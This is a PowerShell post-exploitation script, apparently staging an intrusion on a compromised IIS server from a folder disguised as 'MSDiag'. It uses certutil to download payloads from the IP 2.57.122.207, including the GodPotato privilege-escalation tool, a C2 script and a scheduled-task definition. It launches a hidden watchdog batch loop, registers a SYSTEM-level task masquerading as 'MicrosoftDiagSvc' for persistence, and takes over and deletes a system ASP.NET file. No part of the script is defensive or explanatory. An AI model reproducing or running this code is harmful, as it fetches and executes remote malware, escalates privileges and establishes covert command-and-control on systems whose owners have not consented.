$ErrorActionPreference='Continue'
$D='C:\ProgramData\MSDiag'
$md='a1b2f98b'
$log="$D\fin.log"
function L($s){ Add-Content -Path $log -Value ((Get-Date -Format 'o')+' '+$s) }
L 'start'
# --- 0: kill old loop cmd instances (cmd threads running ...wd.bat)
Get-CimInstance Win32_Process -Filter "Name='cmd.exe'" | Where-Object { $_.CommandLine -match 'wd\.bat' } | ForEach-Object { try { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue } catch {} }
Start-Sleep -Seconds 2
try { Stop-Process -Name w -Force -ErrorAction SilentlyContinue } catch {}
Start-Sleep -Seconds 1
# --- 1: install wd.bat v3
$wd="$D\wd.bat"
if(Test-Path $wd){ Remove-Item -Force $wd -ErrorAction SilentlyContinue }
& certutil -urlcache -f "http://2.57.122.207:8896/iis_wd_p_$md.bat" $wd | Out-Null
if(-not (Test-Path $wd)){ L 'wd.bat download FAILED' }
else {
  $c=Get-Content $wd -Raw
  if($c -match 'raw\.githubusercontent\.com'){ L 'wd3 OK' } else { L 'wd3 NOT github content' }
}
Start-Process -FilePath cmd.exe -ArgumentList '/c', $wd -WindowStyle Hidden
Start-Sleep -Seconds 8
$w=(Get-Process -Name w -ErrorAction SilentlyContinue | Measure-Object).Count
L "w.exe count after loop start: $w"
# --- 2: GodPotato pieces
& certutil -urlcache -f "http://2.57.122.207:8896/GodPotato-NET4.exe" "$D\gp.exe" | Out-Null
& certutil -urlcache -f "http://2.57.122.207:8896/iis_c2_$md.ps1" "$D\diag.ps1" | Out-Null
& certutil -urlcache -f "http://2.57.122.207:8896/c2_task.xml" "$D\c2.xml" | Out-Null
L ('gp exists: ' + (Test-Path "$D\gp.exe") + ' diag: ' + (Test-Path "$D\diag.ps1") + ' c2xml: ' + (Test-Path "$D\c2.xml"))
# --- 3: C2 task via godpotato
& "$D\gp.exe" -cmd "schtasks /create /tn MicrosoftDiagSvc /xml $D\c2.xml /f" > "$D\c2o.txt" 2>&1
& "$D\gp.exe" -cmd "schtasks /run /tn MicrosoftDiagSvc" > "$D\c2r.txt" 2>&1
$o2=(Get-Content "$D\c2o.txt" -ErrorAction SilentlyContinue | Out-String)
if($o2 -match 'correct|creada|creada correctamente|create|creado|correcto'){ L 'c2 task create ok' } else { L ('c2 task create: '+$o2.Substring([Math]::Max(0,$o2.Length-200))) }
L 'c2 task started'
Start-Sleep -Seconds 35
# --- 4: patch: takeown / icacls / del default.aspx
$ws=Split-Path (Get-Content "$D\c2.xml" -ErrorAction SilentlyContinue) -ErrorAction SilentlyContinue
$target='C:\Windows\WinSxS\x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb\default.aspx'
L "target=$target exists=$(Test-Path $target)"
if(Test-Path $target){
  & "$D\gp.exe" -cmd "takeown /f $target" > "$D\tk.txt" 2>&1
  & "$D\gp.exe" -cmd "icacls $target /grant *S-1-1-0:F" > "$D\ic.txt" 2>&1
  Start-Sleep -Seconds 1
  Remove-Item -Force $target -ErrorAction SilentlyContinue
  if(Test-Path $target){ L 'PATCH FAILED still exists' } else { L 'PATCHED' }
} else { L 'no target (already gone)' }
L 'DONE'
